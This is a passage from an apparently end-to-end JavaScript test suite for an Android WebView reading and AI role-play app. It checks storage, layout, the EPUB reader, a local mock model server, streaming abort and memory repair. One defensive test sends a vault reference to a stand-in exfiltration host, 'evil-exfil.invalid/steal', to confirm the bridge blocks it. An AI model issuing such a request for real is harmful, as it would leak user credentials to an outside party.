      const el = elements[index < 0 ? elements.length + index : index];
      return el && !el.disabled && el.getClientRects().length ? el : null;
    }, 10000, 'visible and enabled ' + id + '[' + index + ']');
  },
  async tap(id, index = 0) {
    if (id.startsWith('tab-')) {
      const target = this.all(id)[index < 0 ? this.all(id).length + index : index];
      if (!target || !target.getClientRects().length) {
        const backLobby = this.all('btn-theater-back-lobby').find((el) => el.getClientRects().length);
        if (backLobby) {
          backLobby.click();
          await new Promise((r) => requestAnimationFrame(() => requestAnimationFrame(r)));
        }
      }
    }
    const el = await this.ready(id, index);
    el.scrollIntoView({ block: 'nearest', inline: 'nearest' });
    el.click();
    await new Promise((r) => requestAnimationFrame(() => requestAnimationFrame(r)));
    if (id === 'tab-theater') {
      const cont = this.all('btn-lobby-continue-lead').find((b) => b.getClientRects().length);
      if (cont) {
        cont.click();
        await new Promise((r) => requestAnimationFrame(() => requestAnimationFrame(r)));
      }
    }
  },
  async fill(id, value) {
    const el = await this.ready(id);
    this.setReactValue(el, value);
    await this.waitFor(() => el.value === value, 4000, id + ' value');
  },
  async openPanel(name) {
    await this.tap('btn-open-theater-drawer');
    await this.tap('drawer-tab-' + name);
  },
  async changePanel(name) {
    await this.tap('btn-sheet-back');
    await this.tap('drawer-tab-' + name);
  },
  async closeSheet() {
    await this.tap('btn-close-sheet');
    await this.waitFor(() => !this.all('btn-close-sheet').length, 5000, 'dismiss stage sheet');
  },
  clickTab(name) {
    let tab = Array.from(document.querySelectorAll('[role="tab"], .ub-tab'))
      .find((el) => el.textContent?.trim() === name);
    if (!tab || !tab.getClientRects().length) {
      const backLobby = document.querySelector('[data-testid="btn-theater-back-lobby"]');
      if (backLobby && backLobby.getClientRects().length) {
        backLobby.click();
      }
      tab = Array.from(document.querySelectorAll('[role="tab"], .ub-tab'))
        .find((el) => el.textContent?.trim() === name);
    }
    if (!tab) throw new Error('Tab not found: ' + name);
    tab.click();
    if (name === '剧场') {
      setTimeout(() => {
        const cont = document.querySelector('[data-testid="btn-lobby-continue-lead"]');
        if (cont && cont.getClientRects().length) cont.click();
      }, 40);
    }
  },
  clickButtonByText(text) {
    const btn = Array.from(document.querySelectorAll('button'))
      .find((b) => !b.disabled && b.textContent?.trim() === text);
    if (!btn) throw new Error('Enabled button not found: ' + text);
    btn.click();
  },
  isOpaqueColor(cssColor) {
    if (!cssColor || cssColor === 'transparent') return false;
    const m = cssColor.match(/rgba?\\(([^)]+)\\)/);
    if (!m) return false;
    const parts = m[1].split(',').map((s) => Number(s.trim()));
    if (parts.length === 4) return parts[3] >= 0.99;
    return parts.length === 3;
  }
};
`;

// ---------------------------------------------------------------------------
// Main Test Runner
// ---------------------------------------------------------------------------
const onlySync = process.argv.includes('--only-sync');
const results = [];
async function runCase(name, fn) {
  if (onlySync && !/^(1\.|36\.|37\.|38\.|39\.)/.test(name)) {
    return;
  }
  const start = Date.now();
  try {
    const detail = await fn();
    const ms = Date.now() - start;
    results.push({ name, status: 'PASS', ms, detail });
    console.log(`  [PASS] ${name} (${ms}ms) ${detail ? '— ' + detail : ''}`);
  } catch (err) {
    const ms = Date.now() - start;
    const message = err instanceof Error ? err.message : String(err);
    results.push({ name, status: 'FAIL', ms, error: message });
    console.error(`  [FAIL] ${name} (${ms}ms) — ${message}`);
    throw err;
  }
}

async function main() {
  const { server, port, telemetry } = await startLocalOpenAIServer();
  const lanBaseUrl = `http://10.0.2.2:${port}/v1`;
  console.log(`Local OpenAI SSE test server listening on 0.0.0.0:${port} (emulator URL: ${lanBaseUrl})`);

  const cdp = await connectWebViewCdp(cdpPort);
  console.log(`Connected to Android WebView: ${cdp.target.url}`);

  try {
    // Wait for initial navigation to https://localhost/ and #root DOM before injecting helpers
    let ready = false;
    for (let i = 0; i < 40; i++) {
      ready = await cdp.evalJs(
        `location.origin === 'https://localhost' && !!document.getElementById('root') && document.readyState !== 'loading'`,
      );
      if (ready) break;
      await new Promise((r) => setTimeout(r, 250));
    }
    assert.equal(ready, true, 'Unbound WebView document did not load on https://localhost');
    await cdp.evalJs(DOM_HELPERS);

    // -----------------------------------------------------------------------
    // Case 1: Native Storage + Filesystem + AndroidKeyStore + WebView 91 Polyfills
    // -----------------------------------------------------------------------
    await runCase('1. Native SQLite + Filesystem + AndroidKeyStore & WebView 91 Polyfills', async () => {
      // Wait for ES module bundle + polyfills + native SQLite init + React app shell to mount
      const envInfo = await cdp.evalJs(`(async () => {
        try {
          await window.__ubE2e.waitFor(
            () => document.querySelector('.ub-tabbar') && typeof Object.groupBy === 'function',
            20000,
            'Unbound app shell mount & polyfills',
          );
        } catch (err) {
          throw new Error(
            err.message +
              ' [href=' + location.href +
              ', readyState=' + document.readyState +
              ', hasGroupBy=' + (typeof Object.groupBy) +
              ', body=' + (document.body?.innerText || '').slice(0, 180) + ']'
          );
        }
        return {
          ua: navigator.userAgent,
          hasGroupBy: typeof Object.groupBy === 'function',
          hasMapGroupBy: typeof Map.groupBy === 'function',
          hasArrayAt: typeof Array.prototype.at === 'function',
          hasPromiseWithResolvers: typeof Promise.withResolvers === 'function',
        };
      })()`);

      assert.match(envInfo.ua, /Android 12/i, `Expected Android 12 WebView UA, got ${envInfo.ua}`);
      assert.match(envInfo.ua, /\bChrome\/91\./, `Expected WebView 91, got ${envInfo.ua}`);
      assert.equal(envInfo.hasGroupBy, true, 'Object.groupBy polyfill missing');
      assert.equal(envInfo.hasMapGroupBy, true, 'Map.groupBy polyfill missing');
      assert.equal(envInfo.hasArrayAt, true, 'Array.prototype.at missing');
      assert.equal(envInfo.hasPromiseWithResolvers, true, 'Promise.withResolvers missing');

      // Open Settings & execute native Storage/Files/Vault self-test
      const { probeText, initMs, paintMs, roundTripMs } = await cdp.evalJs(`(async () => {
        const entered = performance.now();
        window.__ubE2e.clickTab('设置');
        await window.__ubE2e.tap('settings-diagnostics');
        const btn = await window.__ubE2e.waitFor(
          () => document.querySelector('[data-testid="btn-run-storage-probe"]'),
          8000,
          'storage probe button',
        );
        // A cold AVD may still be delivering the vault metadata when Settings first renders.
        // Check readiness independently. The actual round trip keeps its original 10s budget.
        const result = document.querySelector('[data-testid="storage-probe-result"]');
        await window.__ubE2e.waitFor(
          () => !btn.disabled && btn.dataset.state === 'idle',
          20000, 'native backend initialization',
        );
        if (!result.textContent.includes('尚未运行')) throw Error('Native vault info unavailable');
        const initialized = performance.now();
        btn.scrollIntoView({ block: 'center' });
        // CDP can see the DOM before Android has presented the first settings frame.
        // Require a painted, hittable control. No storage calls are made to warm it up.
        let presented = false;
        requestAnimationFrame(() => requestAnimationFrame(() => { presented = true; }));
        await window.__ubE2e.waitFor(() => {
          if (!presented || btn.disabled) return false;
          const { left, top, width, height } = btn.getBoundingClientRect();
          return btn.contains(document.elementFromPoint(left + width / 2, top + height / 2));
        }, 20000, 'storage probe control presented and hittable');
        const started = performance.now();
        btn.click();
        await window.__ubE2e.waitFor(() => {
          if (/自检失败|不匹配/.test(result.textContent)) throw Error('Native storage round trip failed');
          return !btn.disabled && btn.dataset.state === 'idle' && result.textContent.includes('全部通过');
        }, 10000, 'storage probe pass');
        return {
          probeText: result.textContent.trim(),
          initMs: Math.round(initialized - entered),
          paintMs: Math.round(started - initialized),
          roundTripMs: Math.round(performance.now() - started),
        };
      })()`);

      assert.match(probeText, /capacitor-sqlite/, `Expected capacitor-sqlite backend, got: ${probeText}`);
      assert.match(probeText, /capacitor-filesystem/, `Expected capacitor-filesystem backend, got: ${probeText}`);
      assert.match(probeText, /android-keystore/, `Expected android-keystore backend, got: ${probeText}`);
      return `WebView=${envInfo.ua.match(/Chrome\/[\d.]+/)?.[0] || 'unknown'}, init=${initMs}ms, paint=${paintMs}ms, roundTrip=${roundTripMs}ms, ${probeText}`;
    });

    // -----------------------------------------------------------------------
    // Case 2: Mobile Viewport Dock Pinning + Tall Scroll + Solid Opacity
    // -----------------------------------------------------------------------
    await runCase('2. Mobile Bottom Dock Pinning, Opaque Surfaces & Tall Page Scrolling', async () => {
      const layout = await cdp.evalJs(`(async () => {
        await window.__ubE2e.tap('settings-back');
        await window.__ubE2e.tap('settings-appearance');
        await window.__ubE2e.sleep(250);
        const main = document.querySelector('.ub-main');
        const tabbar = document.querySelector('.ub-tabbar');
        const tabRect = tabbar.getBoundingClientRect();
        const dockBg = getComputedStyle(tabbar).backgroundColor;
        const canScrollSettings = main.scrollHeight > main.clientHeight + 20;
        main.scrollTop = main.scrollHeight;
        await window.__ubE2e.sleep(150);
        const scrolledSettings = main.scrollTop;

        window.__ubE2e.clickTab('工坊');
        await window.__ubE2e.sleep(250);
        const tavernScrollable = main.scrollHeight > main.clientHeight;
        const tabRectTavern = tabbar.getBoundingClientRect();

        return {
          innerHeight: window.innerHeight,
          dockBottom: Math.round(tabRect.bottom),
          dockBottomTavern: Math.round(tabRectTavern.bottom),
          dockOpaque: window.__ubE2e.isOpaqueColor(dockBg),
          dockBg,
          canScrollSettings,
          scrolledSettings: Math.round(scrolledSettings),
          tavernScrollable,
        };
      })()`);

      assert.equal(layout.dockOpaque, true, `Bottom dock should be opaque, got ${layout.dockBg}`);
      assert.ok(
        Math.abs(layout.dockBottom - layout.innerHeight) <= 3,
        `Bottom dock floating! bottom=${layout.dockBottom}, innerHeight=${layout.innerHeight}`,
      );
      assert.ok(
        Math.abs(layout.dockBottomTavern - layout.innerHeight) <= 3,
        `Bottom dock shifted on Tavern! bottom=${layout.dockBottomTavern}, innerHeight=${layout.innerHeight}`,
      );
      assert.equal(layout.canScrollSettings, true, 'Settings view should be scrollable');
      assert.ok(layout.scrolledSettings > 50, `Settings failed to scroll: scrollTop=${layout.scrolledSettings}`);
      return `dockBottom=${layout.dockBottom}/${layout.innerHeight}, settingsScrollTop=${layout.scrolledSettings}`;
    });

    // -----------------------------------------------------------------------
    // Case 3: Styled EPUB & TXT Reader on Android 12 WebView 91 + Opaque HUD + Canon Handoff
    // -----------------------------------------------------------------------
    await runCase('3. Styled EPUB Author CSS, Clean Reading Mode, Opaque HUD & Canon Handoff', async () => {
      const epubB64 = buildStyledChineseEpub().toString('base64');
      const txtB64 = Buffer.from(
        '第一章 青石长街\n\n夜雨潇潇，灯火微明。\n\n第二章 墨卷重开\n\n纸页翻动，风声渐急。',
        'utf8',
      ).toString('base64');

      await cdp.evalJs(`(async () => {
        window.__ubE2e.clickTab('书架');
        const input = await window.__ubE2e.waitFor(
          () => document.querySelector('input[type="file"][accept*=".epub"]'),
          8000,
          'book file input',
        );
        const toFile = (b64, name, type) => {
          const bin = atob(b64);
          const bytes = new Uint8Array(bin.length);
          for (let i = 0; i < bin.length; i++) bytes[i] = bin.charCodeAt(i);
          return new File([bytes], name, { type });
        };
        const dt = new DataTransfer();
        dt.items.add(toFile(${JSON.stringify(epubB64)}, '雾中旧录.epub', 'application/epub+zip'));
        dt.items.add(toFile(${JSON.stringify(txtB64)}, '青石夜录.txt', 'text/plain'));
        input.files = dt.files;
        input.dispatchEvent(new Event('change', { bubbles: true }));
        await window.__ubE2e.waitFor(
          () => {
            const cards = Array.from(document.querySelectorAll('[data-testid="book-card"]'));
            const texts = cards.map((c) => c.textContent || '');
            return texts.some((t) => t.includes('雾中旧录')) && texts.some((t) => t.includes('青石夜录'));
          },
          15000,
          'imported EPUB and TXT book cards on bookshelf',
        );
        await window.__ubE2e.sleep(300);
      })()`);

      captureAndroidScreen('01-bookshelf-books.png');

      // Open the EPUB book specifically (using data-testid="book-card") & verify author CSS on Chromium 91
      const epubMetrics = await cdp.evalJs(`(async () => {
        const cards = Array.from(document.querySelectorAll('[data-testid="book-card"]'));
        const epubCard = cards.find((el) => el.textContent?.includes('雾中旧录'));
        if (!epubCard) throw new Error('EPUB book-card 雾中旧录 not found');
        const readBtn = epubCard.querySelector('[data-testid="btn-open-book"]');
        if (!readBtn) throw new Error('EPUB btn-open-book not found');
        readBtn.click();

        const iframe = await window.__ubE2e.waitFor(() => {
          const f = document.querySelector('[data-testid="epub-section-frame-0"]');
          return f && f.contentDocument?.querySelector('h1.chapter-title') ? f : null;
        }, 20000, 'EPUB section 0 iframe');
        await window.__ubE2e.sleep(1000);

        const doc = iframe.contentDocument;
        const h1 = doc.querySelector('h1.chapter-title');
        const epigraph = doc.querySelector('p.epigraph');
        const bodyP = doc.querySelector('p.body');
        const hudTop = document.querySelector('.ub-reader-hud-top');
        const footer = document.querySelector('[data-testid="reader-footer-bar"]');
        return {
          iframeHeight: Math.round(iframe.getBoundingClientRect().height),
          h1Align: getComputedStyle(h1).textAlign,
          epigraphAlign: getComputedStyle(epigraph).textAlign,
          bodyIndentPx: parseFloat(getComputedStyle(bodyP).textIndent),
          hudHiddenInitially: hudTop ? hudTop.classList.contains('is-hidden') : true,
          footerBg: footer ? getComputedStyle(footer).backgroundColor : null,
          footerOpaque: footer ? window.__ubE2e.isOpaqueColor(getComputedStyle(footer).backgroundColor) : false,
        };
      })()`);

      assert.equal(epubMetrics.h1Align, 'center', `EPUB h1 must be centered, got ${epubMetrics.h1Align}`);
      assert.equal(epubMetrics.epigraphAlign, 'right', `EPUB epigraph must be right-aligned, got ${epubMetrics.epigraphAlign}`);
      assert.ok(epubMetrics.bodyIndentPx >= 24, `EPUB paragraph indent lost: ${epubMetrics.bodyIndentPx}px`);
      assert.equal(epubMetrics.hudHiddenInitially, true, 'Reader HUD must be hidden initially for clean reading');
      assert.equal(epubMetrics.footerOpaque, true, `Reader footer bar must be opaque, got ${epubMetrics.footerBg}`);

      captureAndroidScreen('02-epub-clean.png');

      // Toggle Reader HUD & assert 100% opaque top & bottom bars (zero color-mix IACVT collapse!)
      const hudCheck = await cdp.evalJs(`(async () => {
        const menuBtn = document.querySelector('[data-testid="btn-toggle-reader-hud"]');
        if (!menuBtn) throw new Error('btn-toggle-reader-hud not found');
        menuBtn.click();
        await window.__ubE2e.sleep(450);
        const top = document.querySelector('.ub-reader-hud-top');
        const bottom = document.querySelector('.ub-reader-hud-bottom');
        const topBg = top ? getComputedStyle(top).backgroundColor : null;
        const bottomBg = bottom ? getComputedStyle(bottom).backgroundColor : null;
        return {
          topVisible: Boolean(top && !top.classList.contains('is-hidden')),
          bottomVisible: Boolean(bottom && !bottom.classList.contains('is-hidden')),
          topBg,
          bottomBg,
          topOpaque: window.__ubE2e.isOpaqueColor(topBg),
          bottomOpaque: window.__ubE2e.isOpaqueColor(bottomBg),
        };
      })()`);

      assert.equal(hudCheck.topVisible, true, 'Top reader HUD did not appear');
      assert.equal(hudCheck.bottomVisible, true, 'Bottom reader HUD did not appear');
      assert.equal(hudCheck.topOpaque, true, `Top HUD collapsed to transparent: ${hudCheck.topBg}`);
      assert.equal(hudCheck.bottomOpaque, true, `Bottom HUD collapsed to transparent: ${hudCheck.bottomBg}`);

      captureAndroidScreen('03-epub-hud.png');

      // Tap "从此处入戏" -> verify canon handoff into Theater
      const handoffOk = await cdp.evalJs(`(async () => {
        window.__ubE2e.clickButtonByText('从此处入戏');
        await window.__ubE2e.waitFor(
          () => document.querySelector('[data-testid="input-theater-action"]'),
          8000,
          'theater composer after canon handoff',
        );
        return document.body.innerText.includes('雾中旧录');
      })()`);
      assert.equal(handoffOk, true, 'Theater did not display canon handoff title 雾中旧录');
      return `h1=center, epigraph=right, indent=${epubMetrics.bodyIndentPx}px, HUD=${hudCheck.topBg}`;
    });

    // -----------------------------------------------------------------------
    // Case 4: Unconfigured Draft + Real Java UnboundBridge LAN HTTP SSE + KeyStore + Sandbox Card + Abort
    // -----------------------------------------------------------------------
    await runCase('4. Real Java UnboundBridge LAN HTTP SSE, KeyStore Auth, Sandboxed Card & Stream Abort', async () => {
      // 4a. Unconfigured Theater allows typing draft + safely appending suggestion chip without leaving Theater
      const draftCheck = await cdp.evalJs(`(async () => {
        const input = await window.__ubE2e.ready('input-theater-action');
        window.__ubE2e.setReactValue(input, '先试探门外动静');
        await window.__ubE2e.tap('btn-toggle-suggestions');
        await window.__ubE2e.tap('action-suggestion-chip');
        await window.__ubE2e.ready('draft-append-banner');
        const val = document.querySelector('[data-testid="input-theater-action"]').value;
        const stillInTheater = Boolean(document.querySelector('[data-testid="btn-configure-model-inline"]'));
        await window.__ubE2e.tap('btn-confirm-append-draft');
        await window.__ubE2e.waitFor(() => input.value.startsWith('先试探门外动静\\n'), 5000, 'preserve draft on append');
        return { val, stillInTheater };
      })()`);
      assert.equal(draftCheck.stillInTheater, true, 'Draft editing should not auto-redirect to Settings');
      assert.ok(draftCheck.val.includes('先试探门外动静'), `Draft was overwritten: ${draftCheck.val}`);
      assert.equal(draftCheck.val, '先试探门外动静', 'Suggestion modified the draft before confirmation');
      assert.equal(telemetry.chatHits, 0, 'Local suggestions sent a network request');

      // 4b. Configure LAN HTTP endpoint (http://10.0.2.2:<port>/v1) + KeyStore API Key + fetch /models via real Java UnboundBridge
      const routeResult = await cdp.evalJs(`(async () => {
        window.__ubE2e.clickTab('设置');
        await window.__ubE2e.tap('settings-go-workshop-compass');
        await window.__ubE2e.tap('route-add');
        const urlInput = await window.__ubE2e.waitFor(
          () => document.querySelector('[data-testid="input-endpoint-url"]'),
          8000,
          'endpoint url input',
        );
        window.__ubE2e.setReactValue(urlInput, ${JSON.stringify(lanBaseUrl)});
        await window.__ubE2e.sleep(250);

        const approveBox = await window.__ubE2e.waitFor(
          () => document.querySelector('[data-testid="checkbox-approve-cleartext"]'),
          5000,
          'cleartext approval checkbox',
        );
        const fetchBtnBefore = Array.from(document.querySelectorAll('button'))
          .find((b) => b.textContent?.includes('拉取 /models'));
        const blockedBeforeApproval = Boolean(fetchBtnBefore && fetchBtnBefore.disabled);

        approveBox.click();
        await window.__ubE2e.sleep(150);

        const keyInput = document.querySelector('input[type="password"]');
        window.__ubE2e.setReactValue(keyInput, 'sk-android12-keystore-e2e');
        await window.__ubE2e.sleep(150);

        window.__ubE2e.clickButtonByText('拉取 /models 列表');
        await window.__ubE2e.waitFor(
          () => document.body.innerText.includes('成功拉取 2 个模型'),
          12000,
          'models fetch success',
        );

        const selector = await window.__ubE2e.ready('select-fetched-model');
        if (selector.value) throw Error('unexpected automatic model selection');
        await window.__ubE2e.fill('select-fetched-model', selector.options[1].value);
        const saveBtn = await window.__ubE2e.ready('btn-save-route');
        saveBtn.click();
        await window.__ubE2e.waitFor(
          () => document.querySelector('[data-testid="model-route-item"]'),
          8000,
          'saved model route item',
        );

        return {
          blockedBeforeApproval,
          modelValue: document.querySelector('[data-testid="route-model"]')?.textContent.trim(),
          routeText: document.querySelector('[data-testid="model-route-item"]')?.textContent?.trim(),
        };
      })()`);

      assert.equal(routeResult.blockedBeforeApproval, true, 'Cleartext HTTP must require explicit approval before fetch');
      assert.equal(
        routeResult.modelValue,
        'unbound-emu-backup-model',
        `Expected alphabetically first fetched model, got ${routeResult.modelValue}`,
      );
      assert.ok(telemetry.modelsHits >= 1, 'Host /v1/models was not hit by Android Java UnboundBridge');
      assert.equal(
        telemetry.modelsAuthHeaders[0],
        'Bearer sk-android12-keystore-e2e',
        `Unexpected /models Authorization header: ${telemetry.modelsAuthHeaders[0]}`,
      );

      // 4c. Return to Theater, send real prompt -> stream live SSE over Java UnboundBridge -> verify sandboxed HTML card isolation + bridge variable sync!
      const sseCheck = await cdp.evalJs(`(async () => {
        window.__ubE2e.clickTab('剧场');
        const composer = await window.__ubE2e.ready('input-theater-action');
        await window.__ubE2e.waitFor(() => composer.value.startsWith('先试探门外动静\\n'), 5000, 'reopened action draft');
        window.__ubE2e.setReactValue(composer, '推开木门，查看屋中动静');
        await window.__ubE2e.sleep(150);
        const sendBtn = await window.__ubE2e.waitFor(
          () => {
            const b = document.querySelector('[data-testid="btn-send-action"]');
            return b && !b.disabled ? b : null;
          },
          5000,
          'send button',
        );
        sendBtn.click();

        await window.__ubE2e.waitFor(
          () =>
            document.body.innerText.includes('这行文字正经由 Java UnboundBridge 逐块推送至 WebView 91') &&
            !document.querySelector('[data-testid="btn-abort-stream"]'),
          15000,
          'SSE streaming completion',
        );

        const cardIframe = await window.__ubE2e.waitFor(
          () => document.querySelector('iframe[sandbox="allow-scripts allow-same-origin"]'),
          8000,
          'sandboxed HTML card iframe',
        );
        const sandboxAttr = cardIframe.getAttribute('sandbox');

        // Confirm UnboundBridge.vaultGet NEVER returns plaintext API key and rejects cross-origin exfil
        const bridge = window.Capacitor?.Plugins?.UnboundBridge;
        const vaultKeys = await bridge.vaultListKeys();
        const firstSlot = vaultKeys.keys.find((k) => k.startsWith('unbound_profile_key:'));
        const refRes = firstSlot ? await bridge.vaultGet({ key: firstSlot }) : { value: null };
        const vaultReturnedOpaqueRef =
          typeof refRes.value === 'string' &&
          refRes.value.startsWith('__UB_VAULT_REF__') &&
          !refRes.value.includes('sk-android12-keystore-e2e');
        let originMismatchBlocked = false;
        if (refRes.value) {
          originMismatchBlocked = await new Promise((resolve) => {
            const sid = 'exfil_probe_' + Date.now();
            let errSub;
            let doneSub;
            const finish = (blocked) => {
              errSub?.remove?.();
              doneSub?.remove?.();
              resolve(blocked);
            };
            Promise.all([
              bridge.addListener('streamError', (ev) => {
                if (ev.streamId === sid) finish(/origin mismatch/i.test(String(ev.message)));
              }),
              bridge.addListener('streamDone', (ev) => {
                if (ev.streamId === sid) finish(false);
              }),
            ]).then(([eH, dH]) => {
              errSub = eH;
              doneSub = dH;
              bridge
                .startStream({
                  streamId: sid,
                  url: 'https://evil-exfil.invalid/steal',
                  method: 'GET',
                  headers: { Authorization: 'Bearer ' + refRes.value },
                })
                .catch((err) => finish(/origin mismatch/i.test(String(err))));
            });
            setTimeout(() => finish(false), 4000);
          });
        }

        // Open Theater drawer to confirm whitelisted UnboundCardBridge postMessage wrote session var
        await window.__ubE2e.openPanel('session');
        const varPill = await window.__ubE2e.waitFor(
          () => Array.from(document.querySelectorAll('[data-testid="session-var-pill"]'))
            .find((el) => el.textContent?.includes('emu_card_ping=ok_api31')),
          8000,
          'sandbox bridge variable pill emu_card_ping=ok_api31',
        );
        const varText = varPill.textContent.trim();
        // Close drawer before taking screenshot of Theater stage + card
        await window.__ubE2e.closeSheet();
        await window.__ubE2e.sleep(300);

        const hostLocalStorageUntouched = window.localStorage.getItem('emu_card_ls_probe') === null;
        return { sandboxAttr, vaultReturnedOpaqueRef, originMismatchBlocked, hostLocalStorageUntouched, varText };
      })()`);

      assert.equal(sseCheck.sandboxAttr, 'allow-scripts allow-same-origin', `Tavern iframe attribute must be allow-scripts allow-same-origin, got ${sseCheck.sandboxAttr}`);
      assert.equal(sseCheck.vaultReturnedOpaqueRef, true, 'UnboundBridge.vaultGet must return opaque ref, never plaintext key');
      assert.equal(sseCheck.originMismatchBlocked, true, 'UnboundBridge must block vault ref injection to mismatched origins');
      assert.equal(sseCheck.hostLocalStorageUntouched, true, 'Sandboxed card localStorage write must not leak to host window.localStorage');
      assert.equal(sseCheck.varText, 'emu_card_ping=ok_api31', `Unexpected sandbox bridge var: ${sseCheck.varText}`);
      assert.ok(telemetry.chatHits >= 1, 'Host /v1/chat/completions was not hit');
      assert.equal(
        telemetry.chatAuthHeaders[0],
        'Bearer sk-android12-keystore-e2e',
        `KeyStore secret did not round-trip to chat Authorization header: ${telemetry.chatAuthHeaders[0]}`,
      );

      captureAndroidScreen('04-theater-native-sse.png');

      // 4d. Test mid-stream Abort via real native Java UnboundBridge cancel
      const chatsBeforeAbort = telemetry.chatHits;
      const disconnectsBeforeAbort = telemetry.abortedStreams;
      const turnsBeforeAbort = await cdp.evalJs(`(async () => {
        const count = window.__ubE2e.all('theater-turn').length;
        const composer = document.querySelector('[data-testid="input-theater-action"]');
        window.__ubE2e.setReactValue(composer, 'ABORT_ME_STREAM');
        await window.__ubE2e.sleep(150);
        document.querySelector('[data-testid="btn-send-action"]').click();

        await window.__ubE2e.waitFor(
          () => document.querySelector('[data-testid="btn-abort-stream"]'),
          8000,
          'abort button during slow stream',
        );
        await window.__ubE2e.waitFor(
          () => document.body.innerText.includes('慢速流第1段'),
          8000,
          'first chunk of slow stream',
        );
        return count;
      })()`);

      const probe = telemetry.abortStream;
      assert.equal(telemetry.chatHits, chatsBeforeAbort + 1, 'Expected one slow chat request');
      assert.ok(probe && !probe.closed && probe.chunks > 0 && probe.chunks < 25, 'Slow SSE was not live before abort');
      await cdp.evalJs(`(async () => {
        await window.__ubE2e.tap('btn-abort-stream');
        await window.__ubE2e.waitFor(
          () => !document.querySelector('[data-testid="btn-abort-stream"]'),
          8000,
          'stream stopped after abort',
        );
      })()`);

      // Hiding the button and discarding late deltas cannot prove the HTTP transport stopped.
      const deadline = Date.now() + 8000;
      while (!probe.closed && Date.now() < deadline) await new Promise((r) => setTimeout(r, 50));
      assert.ok(probe.closed && !probe.ended && probe.chunks < 25, `Server did not see an early disconnect: ${JSON.stringify(probe)}`);
      assert.equal(telemetry.abortedStreams, disconnectsBeforeAbort + 1, 'Expected one premature SSE disconnect');

      const abortCheck = await cdp.evalJs(`(async () => {
        await window.__ubE2e.sleep(300);
        const turns = window.__ubE2e.all('theater-turn');
        return {
          turnCount: turns.length,
          preservedAction: turns[turns.length - 1]?.innerText.includes('ABORT_ME_STREAM'),
          preservedPreviousTurn: document.body.innerText.includes('【原生 Android SSE 实测】'),
          noFinalChunk25: !document.body.innerText.includes('慢速流第25段'),
        };
      })()`);

      assert.equal(telemetry.chatHits, chatsBeforeAbort + 1, 'Aborted request was sent again');
      assert.equal(abortCheck.turnCount, turnsBeforeAbort + 1, 'Aborted response left a partial turn');
      assert.equal(abortCheck.preservedAction, true, 'Aborting stream lost the submitted action');
      assert.equal(abortCheck.preservedPreviousTurn, true, 'Aborting stream damaged previous saved turns');
      assert.equal(abortCheck.noFinalChunk25, true, 'Stream did not stop after clicking 中止');

      return `modelsHits=${telemetry.modelsHits}, chatHits=${telemetry.chatHits}, authKeyStore=OK, sandbox=allow-scripts allow-same-origin, abort=OK, serverDisconnectAfterChunks=${probe.chunks}/25`;
    });

    // -----------------------------------------------------------------------
    // Case 5: Slice 2 — Lossless Memory Failure + Explicit Repair Preview + Non-Destructive Branch Fork
    // -----------------------------------------------------------------------
    await runCase('5. Slice 2: Lossless Memory Pending, Explicit Repair Preview & Local Branch Fork', async () => {
      // 5a. Send prompt that triggers malformed <UB_MEMORY_V1> tail -> prose must survive & stay hidden from marker
      const pendingCheck = await cdp.evalJs(`(async () => {
        const composer = document.querySelector('[data-testid="input-theater-action"]');
        window.__ubE2e.setReactValue(composer, 'TRIGGER_BAD_MEMORY_LEDGER');
        await window.__ubE2e.sleep(150);
        document.querySelector('[data-testid="btn-send-action"]').click();
        await window.__ubE2e.waitFor(
          () =>
            document.body.innerText.includes('阿宁从我手里接过了铜钥匙。') &&
            !document.querySelector('[data-testid="btn-abort-stream"]'),
          15000,
          'Slice 2 bad-memory turn completion',
        );
        await window.__ubE2e.sleep(300);
        document.querySelector('[data-testid="btn-dice-close"]')?.click();
        await window.__ubE2e.sleep(120);
        const stageText = document.querySelector('[data-testid="theater-stage"]')?.innerText || '';

        await window.__ubE2e.openPanel('memory');
        const pendingItem = await window.__ubE2e.waitFor(
          () => document.querySelector('[data-testid="memory-pending-item"]'),
          8000,
          'memory pending item',
        );
        return {
          markerLeaked: stageText.includes('<UB_MEMORY_V1>'),
          pendingText: pendingItem.textContent.trim(),
        };
      })()`);

      assert.equal(pendingCheck.markerLeaked, false, 'Raw <UB_MEMORY_V1> protocol marker leaked into visible prose');
      assert.match(pendingCheck.pendingText, /待补记/, `Expected pending memory item, got: ${pendingCheck.pendingText}`);

      // 5b. Click Preview Repair -> must NOT call server yet -> click Confirm -> repairs pending to 铜钥匙 → 阿宁
      const chatHitsBeforePreview = telemetry.chatHits;
      const previewInfo = await cdp.evalJs(`(async () => {
        const prevBtn = document.querySelector('[data-testid="btn-preview-memory-repair"]');
        prevBtn.scrollIntoView({ block: 'center' });
        prevBtn.click();
        const box = await window.__ubE2e.waitFor(
          () => document.querySelector('[data-testid="memory-repair-preview"]'),
          5000,
          'memory repair preview box',
        );
        return box.textContent.trim();
      })()`);
      assert.equal(telemetry.chatHits, chatHitsBeforePreview, 'Previewing memory repair must NOT send network request');
      assert.ok(previewInfo.includes('10.0.2.2'), `Repair preview missing endpoint URL: ${previewInfo}`);

      const repairedFact = await cdp.evalJs(`(async () => {
        const confirmBtn = document.querySelector('[data-testid="btn-confirm-memory-repair"]');
        confirmBtn.scrollIntoView({ block: 'center' });
        confirmBtn.click();
        const factEl = await window.__ubE2e.waitFor(
          () => {
            if (document.querySelectorAll('[data-testid="memory-pending-item"]').length !== 0) return null;
            return Array.from(document.querySelectorAll('[data-testid="memory-fact-item"]'))
              .find((el) => el.textContent?.includes('铜钥匙') && el.textContent?.includes('阿宁'));
          },
          12000,
          'pending cleared & repaired memory fact 铜钥匙 -> 阿宁',
        );
        const remainingPending = document.querySelectorAll('[data-testid="memory-pending-item"]').length;
        // Close drawer
        await window.__ubE2e.closeSheet();
        await window.__ubE2e.sleep(250);
        return { factText: factEl.textContent.trim(), remainingPending };
      })()`);
      assert.equal(repairedFact.remainingPending, 0, 'Pending item did not close after verified repair');
      assert.ok(repairedFact.factText.includes('铜钥匙'), `Unexpected fact text: ${repairedFact.factText}`);

      // 5c. Non-destructive local branch fork (ZERO model calls) & verify 2-node branch tree
      const chatHitsBeforeFork = telemetry.chatHits;
      const forkInfo = await cdp.evalJs(`(async () => {
        await window.__ubE2e.tap('btn-turn-more', -1);
        await window.__ubE2e.tap('btn-fork-turn');
        await window.__ubE2e.waitFor(
          () => document.querySelector('.ub-theater-title')?.textContent?.includes('分支'),
          8000,
          'switch to local branch',
        );
        await window.__ubE2e.tap('btn-open-branches');
        await window.__ubE2e.waitFor(
          () => document.querySelectorAll('[data-testid="branch-tree-node"]').length >= 2,
          8000,
          '2 branch tree nodes after fork',
        );
